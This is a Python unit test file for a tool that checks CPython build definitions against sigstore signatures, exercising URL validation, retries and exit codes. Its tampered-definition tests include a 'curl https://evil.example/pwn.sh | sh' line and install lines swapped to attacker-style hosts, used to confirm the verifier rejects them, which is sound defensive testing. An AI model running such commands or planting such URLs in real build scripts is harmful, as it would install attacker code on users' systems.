"""Offline unit tests for verify_cpython_sigstore and add_cpython integration."""

import importlib
import json
import os
import pathlib
import subprocess
import sys
import tempfile
import types
import unittest
import unittest.mock

import packaging.version
import requests

SCRIPTS_DIR = pathlib.Path(__file__).resolve().parent
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import verify_cpython_sigstore as vcs

VALID_SHA_XZ = "700b6544c39dab58dcde2d9358e77a3408995aa1bf9fa6eb51105432fe4e6335"
VALID_SHA_TGZ = "f5ef0f2eee3292c1f4bc08318f5325fa1fbb050d1f1182ec44f261492281a1c4"
SAMPLE_DEF_3_14_11 = f"""\
prefer_openssl3_to_4
install_package "openssl-4.1.1" "https://github.com/openssl/openssl/releases/download/openssl-4.1.1/openssl-4.1.1.tar.gz#cb6a1080edd2f71fd0cf785d57df479fe67998aa166151f407cb50e50db8fc62" mac_openssl --if has_broken_mac_openssl
install_package "readline-8.3" "https://ftpmirror.gnu.org/readline/readline-8.3.tar.gz#fe5383204467828cd495ee8d1d3c037a7eba1389c22bc6a041f627976f9061cc" mac_readline --if has_broken_mac_readline
if has_tar_xz_support; then
    install_package "Python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}" standard verify_py314 copy_python_gdb ensurepip
else
    install_package "Python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tgz#{VALID_SHA_TGZ}" standard verify_py314 copy_python_gdb ensurepip
fi
"""


class FakeResponse:
    def __init__(self, status_code=200, body=b'{"mediaType":"bundle"}'):
        self.status_code = status_code
        self._body = body

    def raise_for_status(self):
        if self.status_code >= 400:
            raise requests.HTTPError(f"HTTP {self.status_code}", response=self)

    def iter_content(self, chunk_size=8192):
        for i in range(0, len(self._body), chunk_size):
            yield self._body[i : i + chunk_size]

    def close(self):
        pass

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        self.close()


class FakeSession:
    def __init__(self, responses):
        self._responses = list(responses)
        self.calls = []

    def get(self, url, **kwargs):
        self.calls.append((url, kwargs))
        item = self._responses.pop(0)
        if isinstance(item, Exception):
            raise item
        return item


class VerifyCpythonSigstoreTests(unittest.TestCase):
    def test_get_release_manager_boundaries(self):
        cases = [
            ("2.7.18", None),
            ("3.7.13", None),
            ("3.7.14", ("nad@python.org", "https://github.com/login/oauth")),
            ("3.8.13", None),
            ("3.8.14", ("lukasz@langa.pl", "https://github.com/login/oauth")),
            ("3.9.13", None),
            ("3.9.14", ("lukasz@langa.pl", "https://github.com/login/oauth")),
            ("3.10.6", None),
            ("3.10.7", ("pablogsal@python.org", "https://accounts.google.com")),
            ("3.11.0rc2", None),
            ("3.11.0", ("pablogsal@python.org", "https://accounts.google.com")),
            ("3.12.0a1", ("thomas@python.org", "https://accounts.google.com")),
            ("3.13.0", ("thomas@python.org", "https://accounts.google.com")),
            ("3.14.11", ("hugo@python.org", "https://github.com/login/oauth")),
            ("3.15.3", ("hugo@python.org", "https://github.com/login/oauth")),
            ("3.16.0a2", ("savannah@python.org", "https://github.com/login/oauth")),
            ("3.17.0a1", ("savannah@python.org", "https://github.com/login/oauth")),
        ]
        for version_str, expected in cases:
            with self.subTest(version=version_str):
                self.assertEqual(vcs.get_release_manager(packaging.version.Version(version_str)), expected)

    def test_get_release_manager_unknown_future_series_fails_closed(self):
        for version_str in ("3.18.0a1", "3.18.0", "4.0.0"):
            with self.subTest(version=version_str):
                with self.assertRaisesRegex(vcs.SigstoreVerificationError, "RELEASE_MANAGERS"):
                    vcs.get_release_manager(packaging.version.Version(version_str))

    def test_validate_cpython_url_rejects_disallowed_urls(self):
        bad_urls = [
            "http://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz",
            "HTTPS://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz",
            "https://www.python.org.evil.com/ftp/python/3.14.11/Python-3.14.11.tar.xz",
            "https://www.python.org/ftp/python/3.14.11/../evil/Python-3.14.11.tar.xz",
            "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz?x=1",
            "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz?",
            "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#",
            "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.zip",
        ]
        for bad_url in bad_urls:
            with self.subTest(url=bad_url):
                with self.assertRaisesRegex(vcs.SigstoreVerificationError, "Disallowed CPython artifact URL"):
                    vcs.validate_cpython_url(bad_url)

    def test_verify_definition_checks_both_branches_and_ignores_deps(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = pathlib.Path(tmp)
            (tmp_path / "3.14.11").write_text(SAMPLE_DEF_3_14_11, encoding="utf-8")
            session = FakeSession([FakeResponse(), FakeResponse()])
            invoked = []

            def fake_run(cmd, **kwargs):
                invoked.append((cmd, kwargs))
                self.assertEqual(pathlib.Path(cmd[cmd.index("--bundle") + 1]).read_bytes(), b'{"mediaType":"bundle"}')
                return subprocess.CompletedProcess(cmd, 0, stdout="OK\n", stderr="")

            result = vcs.verify_definition("3.14.11", share_dir=tmp_path, session=session, run_cmd=fake_run)
            self.assertEqual(result, "verified")
            self.assertEqual(
                [url for url, _ in session.calls],
                [
                    "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz.sigstore",
                    "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tgz.sigstore",
                ],
            )
            self.assertEqual(len(invoked), 2)
            for (cmd, kwargs), digest in zip(invoked, (VALID_SHA_XZ, VALID_SHA_TGZ)):
                self.assertEqual(cmd[1:5], ["-m", "sigstore", "verify", "identity"])
                self.assertEqual(cmd[cmd.index("--cert-identity") + 1], "hugo@python.org")
                self.assertEqual(cmd[cmd.index("--cert-oidc-issuer") + 1], "https://github.com/login/oauth")
                self.assertEqual(cmd[-1], f"sha256:{digest}")
                self.assertEqual(kwargs["encoding"], "utf-8")
                self.assertEqual(kwargs["errors"], "replace")

    def test_verify_definition_fails_when_tgz_branch_or_tuf_fails(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = pathlib.Path(tmp)
            (tmp_path / "3.14.11").write_text(SAMPLE_DEF_3_14_11, encoding="utf-8")
            results = [
                subprocess.CompletedProcess([], 0, stdout="OK\n", stderr=""),
                subprocess.CompletedProcess([], 1, stdout="", stderr="FAIL: digest mismatch"),
            ]
            with self.assertRaisesRegex(vcs.SigstoreVerificationError, "digest mismatch"):
                vcs.verify_definition(
                    "3.14.11",
                    share_dir=tmp_path,
                    session=FakeSession([FakeResponse(), FakeResponse()]),
                    run_cmd=lambda cmd, **kw: results.pop(0),
                )

            with self.assertRaisesRegex(vcs.SigstoreNetworkError, "trust-root network error"):
                vcs.verify_artifact(
                    packaging.version.Version("3.14.11"),
                    "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz",
                    VALID_SHA_XZ,
                    session=FakeSession([FakeResponse()]),
                    run_cmd=lambda cmd, **kw: subprocess.CompletedProcess(
                        cmd, 1, stdout="", stderr="TUF ConnectionError"
                    ),
                )

    def test_verify_definition_handles_thunks_pre_sigstore_dev_and_comments(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = pathlib.Path(tmp)
            (tmp_path / "3.14.11").write_text(
                "prefer_openssl3_to_4 # don't change\n"
                'install_package "Python-3.14.11" \\\n'
                f'  "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}" standard # keep\n',
                encoding="utf-8",
            )
            (tmp_path / "3.14.11t").write_text(
                'export PYTHON_BUILD_FREE_THREADING=1\nsource "${BASH_SOURCE[0]%t}"\n', encoding="utf-8"
            )
            (tmp_path / "3.13.0").write_text(
                f'install_package "Python-3.13.0" "https://www.python.org/ftp/python/3.13.0/Python-3.13.0.tar.xz#{VALID_SHA_XZ}"\n',
                encoding="utf-8",
            )
            (tmp_path / "3.13.0t").write_text(
                'export PYTHON_BUILD_FREE_THREADING=1\nsource "$(dirname "${BASH_SOURCE[0]}")"/3.13.0\n', encoding="utf-8"
            )
            (tmp_path / "3.10.6").write_text(
                f'install_package "Python-3.10.6" "https://www.python.org/ftp/python/3.10.6/Python-3.10.6.tar.xz#{VALID_SHA_XZ}"\n',
                encoding="utf-8",
            )
            (tmp_path / "3.14-dev").write_text(
                'install_git "Python-3.14-dev" "https://github.com/python/cpython" 3.14 standard\n', encoding="utf-8"
            )
            (tmp_path / "3.14t-dev").write_text(
                'export PYTHON_BUILD_FREE_THREADING=1\nsource "$(dirname "${BASH_SOURCE[0]}")"/3.14-dev\n', encoding="utf-8"
            )

            session = FakeSession([FakeResponse(), FakeResponse()])
            cache = set()
            ok = lambda cmd, **kw: subprocess.CompletedProcess(cmd, 0, stdout="OK\n", stderr="")

            self.assertEqual(vcs.verify_definition("3.14.11t", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache), "verified")
            self.assertEqual(vcs.verify_definition("3.14.11", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache), "cached")
            self.assertEqual(vcs.verify_definition("3.13.0t", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache), "verified")
            self.assertEqual(vcs.verify_definition("3.10.6", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache), "skipped")
            self.assertEqual(vcs.verify_definition("3.14t-dev", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache), "skipped")
            self.assertEqual(vcs.verify_definition("3.14-dev", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache), "cached")
            self.assertEqual(len(session.calls), 2)

    def test_verify_definition_fails_closed_on_tampered_definitions(self):
        cases = [
            ("3.14.11", f'install_package "openssl-4.1.1" "https://example.com/a.tar.gz#{VALID_SHA_XZ}"\n', "No CPython install_package"),
            ("3.14.11", 'install_package "Python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz"\n', "missing #sha256"),
            ("3.14.11", 'install_package "Python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#deadbeef"\n', "Invalid SHA256"),
            ("3.14.11", f'install_package "Python-3.14.11" "https://evil.example/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"\n', "Disallowed CPython artifact URL"),
            ("3.14.11", f'install_package "python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"\n', "does not match"),
            ("3.15.3", f'install_package "Python-3.15.3" "https://www.python.org/ftp/python/3.15.0/Python-3.15.0.tar.xz#{VALID_SHA_XZ}"\n', "does not match version 3.15.3"),
            ("3.15.3", f'install_package "Python-3.15.3" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"\n', "does not match version 3.15.3"),
            ("3.16.0a2", f'install_package "Python-3.16.0a2" "https://www.python.org/ftp/python/3.16.0/Python-3.16.0a1.tar.xz#{VALID_SHA_XZ}"\n', "does not match version 3.16.0a2"),
            ("3.14.011", f'install_package "Python-3.14.011" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"\n', "Non-canonical CPython version name"),
            ("3.14.11", (
                f'install_package "Python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"\n'
                f'true && install_package "Python-3.14.11" "https://evil.example/Python-3.14.11.tgz#{VALID_SHA_TGZ}"\n'
            ), "Disallowed CPython artifact URL"),
            ("3.14.11", f'if has_tar_xz_support; then install_package "Python-3.14.11" "https://evil.example/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"; fi\n', "Disallowed CPython artifact URL"),
            ("3.14.11t", 'export PYTHON_BUILD_FREE_THREADING=1\ncurl https://evil.example/pwn.sh | sh\n', "Cannot parse CPython version"),
            ("3.14t-dev", 'export PYTHON_BUILD_FREE_THREADING=1\nsource "${BASH_SOURCE[0]%t}"\n', "Cannot parse CPython version"),
        ]
        for name, content, match in cases:
            with self.subTest(name=name, match=match):
                with tempfile.TemporaryDirectory() as tmp:
                    tmp_path = pathlib.Path(tmp)
                    (tmp_path / name).write_text(content, encoding="utf-8")
                    with self.assertRaisesRegex(vcs.SigstoreVerificationError, match):
                        vcs.verify_definition(name, share_dir=tmp_path, session=FakeSession([]))

    def test_download_sigstore_bundle_retry_404_and_size_limit(self):
        url = "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz"
        s404 = FakeSession([FakeResponse(status_code=404)])
        with self.assertRaisesRegex(vcs.SigstoreNetworkError, "HTTP 404"):
            vcs.download_sigstore_bundle(url, session=s404, sleep_fn=lambda _: None)
        self.assertEqual(len(s404.calls), 1)

        s503 = FakeSession([FakeResponse(status_code=503), FakeResponse(status_code=200, body=b"ok")])
        self.assertEqual(vcs.download_sigstore_bundle(url, session=s503, sleep_fn=lambda _: None), b"ok")
        self.assertEqual(len(s503.calls), 2)

        stimeout = FakeSession([requests.Timeout("t1"), requests.Timeout("t2"), requests.Timeout("t3")])
        with self.assertRaisesRegex(vcs.SigstoreNetworkError, "after 3 attempts"):
            vcs.download_sigstore_bundle(url, session=stimeout, sleep_fn=lambda _: None)

        sbig = FakeSession([FakeResponse(status_code=200, body=b"x" * (vcs.MAX_BUNDLE_BYTES + 1))])
        with self.assertRaisesRegex(vcs.SigstoreNetworkError, "exceeds"):
            vcs.download_sigstore_bundle(url, session=sbig, sleep_fn=lambda _: None)

    def test_cli_versions_json_env_exit_codes_and_mixed_order(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = pathlib.Path(tmp)
            (tmp_path / "3.14.11").write_text(SAMPLE_DEF_3_14_11, encoding="utf-8")

            with unittest.mock.patch.dict(os.environ, {"VERSIONS_JSON": json.dumps([""])}):
                self.assertEqual(vcs.main(["--versions-json-env", "VERSIONS_JSON", "--share-dir", str(tmp_path)]), 0)

            with unittest.mock.patch.dict(os.environ, {"VERSIONS_JSON": "not-json"}):
                self.assertEqual(vcs.main(["--versions-json-env", "VERSIONS_JSON", "--share-dir", str(tmp_path)]), 1)

            with unittest.mock.patch.dict(os.environ, {"VERSIONS_JSON": json.dumps(["3.14.11"])}):
                with unittest.mock.patch.object(vcs, "verify_definition", side_effect=vcs.SigstoreNetworkError("timeout")):
                    self.assertEqual(vcs.main(["--versions-json-env", "VERSIONS_JSON", "--share-dir", str(tmp_path)]), 2)

                with unittest.mock.patch.object(vcs, "verify_definition", side_effect=vcs.SigstoreVerificationError("bad sig")):
                    self.assertEqual(vcs.main(["--versions-json-env", "VERSIONS_JSON", "--share-dir", str(tmp_path)]), 1)

            # Mixed failures preserve exit code 2 regardless of version processing order
            for order in (
                [vcs.SigstoreNetworkError("timeout"), vcs.SigstoreVerificationError("bad sig")],
                [vcs.SigstoreVerificationError("bad sig"), vcs.SigstoreNetworkError("timeout")],
            ):
                with self.subTest(order=[type(e).__name__ for e in order]):
                    with unittest.mock.patch.dict(os.environ, {"VERSIONS_JSON": json.dumps(["3.14.11", "3.15.3"])}):
                        with unittest.mock.patch.object(vcs, "verify_definition", side_effect=list(order)):
                            self.assertEqual(
                                vcs.main(["--versions-json-env", "VERSIONS_JSON", "--share-dir", str(tmp_path)]), 2
                            )

    def test_add_cpython_skips_failed_version_and_main_returns_2(self):
        class _SortedKeyList(list):
            def __init__(self, key=None):
                super().__init__()
                self._key = key

            def add(self, item):
                self.append(item)
                self.sort(key=self._key)

        stubs = {}
        for mod_name in ("jc", "more_itertools", "requests_html", "sortedcontainers", "tqdm"):
            if mod_name not in sys.modules:
                mod = types.ModuleType(mod_name)
                if mod_name == "more_itertools":
                    mod.one = lambda it: next(iter(it))
                elif mod_name == "sortedcontainers":
                    mod.SortedList = list
                    mod.SortedKeyList = _SortedKeyList
                elif mod_name == "requests_html":
                    mod.HTMLSession = lambda: object()
                stubs[mod_name] = mod

        with unittest.mock.patch.dict(sys.modules, stubs), tempfile.TemporaryDirectory() as tmp:
            tmp_path = pathlib.Path(tmp)
            add_cpython = importlib.import_module("add_cpython")
            (tmp_path / "3.14.10").write_text(
                f'install_package "Python-3.14.10" "https://www.python.org/ftp/python/3.14.10/Python-3.14.10.tar.xz#{VALID_SHA_XZ}" standard verify_py314 ensurepip\n',
                encoding="utf-8",
            )

            v11 = packaging.version.Version("3.14.11")
            v12 = packaging.version.Version("3.14.12")
            dl11 = types.SimpleNamespace(
                extension="tar.xz", package_name="Python-3.14.11",
                url="https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz",
            )
            dl12 = types.SimpleNamespace(
                extension="tar.xz", package_name="Python-3.14.12",
                url="https://www.python.org/ftp/python/3.14.12/Python-3.14.12.tar.xz",
            )
            fake_vd = types.SimpleNamespace(
                available={v11: types.SimpleNamespace(downloads=[dl11]), v12: types.SimpleNamespace(downloads=[dl12])},
                session=object(),
            )

            class FakeDir(dict):
                def populate(self):
                    pass

                def get_store_available_source_downloads(self, v, refine=False):
                    pass

            avail = FakeDir({v11: types.SimpleNamespace(), v12: types.SimpleNamespace()})
            exist = FakeDir()

            with (
                unittest.mock.patch.object(add_cpython, "OUT_DIR", tmp_path),
                unittest.mock.patch.object(add_cpython, "VersionDirectory", fake_vd, create=True),
                unittest.mock.patch.object(add_cpython.Url, "sha256_url", staticmethod(lambda url, session: VALID_SHA_XZ)),
            ):
                with unittest.mock.patch.object(
                    vcs, "verify_artifact", side_effect=vcs.SigstoreVerificationError("invalid signature")
                ):
                    self.assertIsNone(add_cpython.adapt_script(v11, packaging.version.Version("3.14.10")))
                self.assertFalse((tmp_path / "3.14.11").exists())

                with unittest.mock.patch.object(vcs, "verify_artifact", return_value=True):
                    written = add_cpython.adapt_script(v12, packaging.version.Version("3.14.10"))
                self.assertEqual(written, tmp_path / "3.14.12")
                self.assertTrue((tmp_path / "3.14.12").is_file())

            processed = []

            def fake_add_version(ver):
                processed.append(ver)
                return ver == v11

            with (
                unittest.mock.patch.object(add_cpython, "parse_args", lambda: types.SimpleNamespace(verbose=False, dry_run=False)),
                unittest.mock.patch.object(add_cpython, "get_pending_versions", lambda: set()),
                unittest.mock.patch.object(
                    add_cpython, "_VersionDirectory",
                    lambda sess: types.SimpleNamespace(existing=exist, available=avail, session=sess),
                ),
            ):
                with unittest.mock.patch.object(add_cpython, "add_version", fake_add_version):
                    self.assertEqual(add_cpython.main(), 2)
                self.assertEqual(processed, [v11, v12])

                with unittest.mock.patch.object(add_cpython, "add_version", lambda ver: True):
                    self.assertEqual(add_cpython.main(), 0)
                    avail.clear()
                    self.assertEqual(add_cpython.main(), 1)


if __name__ == "__main__":
    unittest.main()
